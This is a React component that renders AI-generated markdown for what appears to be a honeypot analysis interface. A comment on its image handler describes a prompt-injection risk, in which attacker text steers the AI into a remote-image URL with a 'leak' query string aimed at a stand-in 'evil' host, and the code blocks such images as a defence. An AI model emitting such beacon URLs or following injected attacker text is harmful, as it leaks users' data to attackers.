import React, { useState } from 'react';
import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { Copy, Check } from 'lucide-react';

interface CyberMarkdownProps {
  content: string;
  className?: string;
}

export const CyberMarkdown: React.FC<CyberMarkdownProps> = ({ content, className = '' }) => {
  const [copiedCodeId, setCopiedCodeId] = useState<string | null>(null);

  const handleCopy = (codeText: string, id: string) => {
    navigator.clipboard.writeText(codeText);
    setCopiedCodeId(id);
    setTimeout(() => setCopiedCodeId(null), 2000);
  };

  return (
    <div className={`cyber-markdown text-slate-200 ${className}`}>
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={{
          // AI output can be steered by attacker text captured in the honeypot.
          // Never auto-load remote images (a prompt-injected ![](https://evil/?leak=...)
          // would beacon out on render); show the alt text instead.
          img: ({ alt }) => (
            <span className="text-slate-500 italic">[image: {alt || 'removed'}]</span>
          ),
          a: ({ href, children }) => (
            <a
              href={href}
              target="_blank"
              rel="noopener noreferrer nofollow"
              className="text-brand-300 underline underline-offset-2 hover:text-white"
            >
              {children}
            </a>
          ),
          h1: ({ children }) => (
            <h1 className="text-lg sm:text-xl font-semibold text-white tracking-tight mt-5 mb-3 first:mt-0">
              {children}
            </h1>
          ),
          h2: ({ children }) => (
            <h2 className="text-base sm:text-lg font-semibold text-white tracking-tight mt-5 mb-2 first:mt-0">
              {children}
            </h2>
          ),
          h3: ({ children }) => (
            <h3 className="text-sm sm:text-base font-semibold text-brand-200 mt-4 mb-1.5">
              {children}
            </h3>
          ),
          h4: ({ children }) => (
            <h4 className="text-sm font-semibold text-slate-200 mt-3 mb-1">
              {children}
            </h4>
          ),
          p: ({ children }) => (
            <p className="text-sm text-slate-300 leading-relaxed my-2">
              {children}
            </p>
          ),
          strong: ({ children }) => (
            <strong className="font-semibold text-white">
              {children}
            </strong>
          ),
          em: ({ children }) => (
            <em className="text-brand-200 not-italic font-medium">
              {children}
            </em>
          ),
          ul: ({ children }) => (
            <ul className="space-y-1.5 my-2.5 pl-4 list-disc marker:text-slate-500 text-sm text-slate-300">
              {children}
            </ul>
          ),
          ol: ({ children }) => (
            <ol className="space-y-1.5 my-2.5 pl-4 list-decimal marker:text-slate-500 text-sm text-slate-300">
              {children}
            </ol>
          ),
          li: ({ children }) => (
            <li className="leading-relaxed pl-1">
              {children}
            </li>
          ),
          table: ({ children }) => (
            <div className="overflow-x-auto my-4 rounded-xl border border-ink-700 bg-ink-950/60">
              <table className="w-full text-left text-xs border-collapse font-mono">
                {children}
              </table>
            </div>
          ),
          thead: ({ children }) => (
            <thead className="bg-ink-850 text-slate-400 text-xs border-b border-ink-700">
              {children}
            </thead>
          ),
          tbody: ({ children }) => (
            <tbody className="divide-y divide-ink-700/70 text-slate-200">
              {children}
            </tbody>
          ),
          tr: ({ children }) => (
            <tr className="hover:bg-ink-800/60 transition-colors">
              {children}
            </tr>
          ),
          th: ({ children }) => (
            <th className="p-3 font-medium text-slate-200">
              {children}
            </th>
          ),
          td: ({ children }) => (
            <td className="p-3 text-slate-300 leading-normal">
              {children}
            </td>
          ),
          blockquote: ({ children }) => (
            <blockquote className="my-3 border-l-2 border-brand-400/60 bg-brand-400/5 px-3 py-2 rounded-r-lg text-sm text-slate-300">
              {children}
            </blockquote>
          ),
          hr: () => (
            <hr className="my-5 border-t border-[#201c36]" />
          ),
          // Code blocks render their own <pre>; avoid nesting one inside another.
          pre: ({ children }) => <>{children}</>,
          code: ({ className, children, ...props }: any) => {
            const codeString = String(children).replace(/\n$/, '');
            const codeId = codeString;

            // react-markdown v10 no longer passes `inline`; fenced blocks have a language class or newlines.
            const inline = !/language-/.test(className || '') && !String(children).includes('\n');
            if (inline) {
              return (
                <code
                  className="px-1.5 py-0.5 rounded bg-[#100e1d] border border-[#201c36] text-amber-200 text-[0.85em] font-mono"
                  {...props}
                >
                  {children}
                </code>
              );
            }

            return (
              <div className="relative group my-3 rounded-xl overflow-hidden border border-[#201c36] bg-black">
                <div className="flex items-center justify-between px-3.5 py-1.5 bg-[#100e1d] border-b border-[#201c36] text-[10px] text-slate-400">
                  <span className="font-medium text-slate-400">
                    {className ? className.replace('language-', '') : 'Code / Payload'}
                  </span>
                  <button
                    onClick={() => handleCopy(codeString, codeId)}
                    className="flex items-center gap-1 px-2 py-0.5 rounded hover:bg-[#201c36] text-slate-400 hover:text-white transition-all"
                    title="Copy code"
                  >
                    {copiedCodeId === codeId ? (
                      <Check className="w-3 h-3 text-signal-300" />
                    ) : (
                      <Copy className="w-3 h-3" />
                    )}
                    <span>{copiedCodeId === codeId ? 'Copied' : 'Copy'}</span>
                  </button>
                </div>
                <pre className="p-3.5 overflow-x-auto text-xs font-mono leading-relaxed text-signal-300">
                  <code>{children}</code>
                </pre>
              </div>
            );
          },
        }}
      >
        {content}
      </ReactMarkdown>
    </div>
  );
};

export default CyberMarkdown;
